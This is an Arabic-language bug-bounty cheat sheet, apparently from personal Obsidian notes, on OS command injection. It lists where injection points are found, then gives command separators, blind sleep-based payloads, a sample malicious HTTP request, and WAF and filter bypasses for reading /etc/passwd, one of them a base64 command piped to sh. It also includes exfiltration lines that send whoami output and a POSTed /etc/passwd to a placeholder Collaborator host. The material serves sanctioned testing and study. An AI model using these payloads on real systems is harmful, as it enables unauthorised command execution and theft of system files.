> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/04-command-injection-and-ssti/README|📁 04-command-injection-and-ssti]]

---

# 🖥️ حقن أوامر نظام التشغيل (OS Command Injection)

> **المرحلة**: 07.4 | **الخطورة**: Critical | **متوسط المكافأة**: $3,000 - $15,000

---

## ⚡ فواصل الأوامر الأساسية (Command Separators)
جرب إلحاق هذه الرموز بالمدخلات (مثل حقل فحص الـ IP/Ping، حقل تحويل ملفات، حقل اسم المستخدم):

- `; id`
- `| id`
- `|| id`
- `& id`
- `&& id`
- `$(id)`
- `` `id` ``

---

## 🛡️ تجاوز فلاتر المسافات (Whitespace Bypasses)
إذا كان السيرفر يمنع المسافات:
- `$IFS$9`: `cat$IFS$9/etc/passwd`
- `{cat,/etc/passwd}`
- `cat</etc/passwd`
- تجميع الكلمات: `w'h'o'a'm'i`


---

## 🔍 1. الاستطلاع الموجه: أين تعيش ثغرة OS Command Injection؟

تظهر هذه الثغرة عندما يضطر تطبيق الويب لاستدعاء أداة مثبتة على نظام التشغيل (Linux / Windows) عبر دوال مثل `system()`, `exec()`, `popen()`, `child_process.exec()`.  
ابحث فوراً عن هذه الميزات في أي موقع:
1. **أدوات الشبكة والفحص (Network Utilities)**:
   - فحص حالة موقع أو سيرفر، Ping، Nslookup، Whois، Traceroute.
2. **معالجة وتحويل الملفات والوسائط (File & Media Converters)**:
   - تحويل الفيديو والـ Audio (يستدعي `ffmpeg` في الخلفية).
   - ضغط وتصغير الصور (يستدعي `ImageMagick` / `convert`).
   - تحويل HTML إلى PDF (يستدعي `wkhtmltopdf`).
   - فك ضغط أرشيفات أو نسخ احتياطي (`tar`, `zip`, `git clone`).
3. **إرسال البريد الإلكتروني عبر `sendmail`**:
   - أحياناً يمرر السيرفر عنوان البريد الإلكتروني مباشرة لأمر `mail` في النظام.

---

## 💥 2. كيفية الاكتشاف والاستغلال خطوة بخطوة في Burp Suite

### السيناريو 1: الحقن المباشر (In-Band Command Injection)
عندما يطبع السيرفر ناتج الأمر في الاستجابة:
```http
POST /api/tools/ping HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

ip=127.0.0.1; id; uname -a
```

### السيناريو 2: الحقن الأعمى الزمني (Blind Time-Based Command Injection)
في 90% من الحالات الحقيقية، لا يطبع السيرفر ناتج الشل على الشاشة! كيف تتأكد أن الأمر نُفّذ؟ **أجبر السيرفر على النوم لـ 10 ثوانٍ**:

```bash
# جرب هذه السلسلة الذهبية في أي حقل تشك فيه:
; sleep 10 #
| sleep 10 #
& sleep 10 &
`sleep 10`
$(sleep 10)
' ; sleep 10 ; '
" ; sleep 10 ; "
```
*(في أنظمة Windows، استخدم `ping -n 10 127.0.0.1` أو `timeout /T 10`).*

---

### السيناريو 3: سحب نتائج الأوامر للخارج عبر Burp Collaborator (Out-of-Band Exfiltration)
بمجرد التأكد من التأخير الزمني، اسحب مخرجات أمر `whoami` أو `cat /etc/passwd` عبر DNS أو HTTP إلى Burp Collaborator:

```bash
# 1. سحب اسم المستخدم في نطاق فرعي عبر nslookup أو curl (لا يتأثر بجدران الحماية!)
; nslookup $(whoami).YOUR-COLLABORATOR.oastify.com #
; curl http://YOUR-COLLABORATOR.oastify.com/$(whoami) #

# 2. إرسال ملف كامل عبر طلب POST إلى Collaborator
; curl -X POST --data-binary @/etc/passwd http://YOUR-COLLABORATOR.oastify.com/ #
```

---

## 🛠️ 3. ترسانة تجاوز الفلاتر وجدران الحماية (WAF & Filter Bypasses)

```bash
# 1. تجاوز فلترة المسافات (Whitespace Bypass)
cat${IFS}/etc/passwd
cat$IFS$9/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
X=$'cat\x20/etc/passwd'&&$X

# 2. تجاوز فلترة أسماء الأوامر المحظورة (مثل حظر كلمة cat أو passwd أو id)
c'a't /e't'c/p'a's's'w'd
c"a"t /e"t"c/p"a"s"s"w"d
c\at /et\c/pas\swd
/usr/bin/c?t /etc/p*sswd
who$@ami

# 3. تجاوز فلترة الشرطة المائلة (Slash / Bypass)
cat ${HOME:0:1}etc${HOME:0:1}passwd
echo "Y2F0IC9ldGMvcGFzc3dk" | base64 -d | sh

# 4. حقن سطر جديد (Newline %0a) عندما تُحظر الفاصلة المنقوطة ; والـ |
127.0.0.1%0aid
127.0.0.1%0acat%20/etc/passwd
```
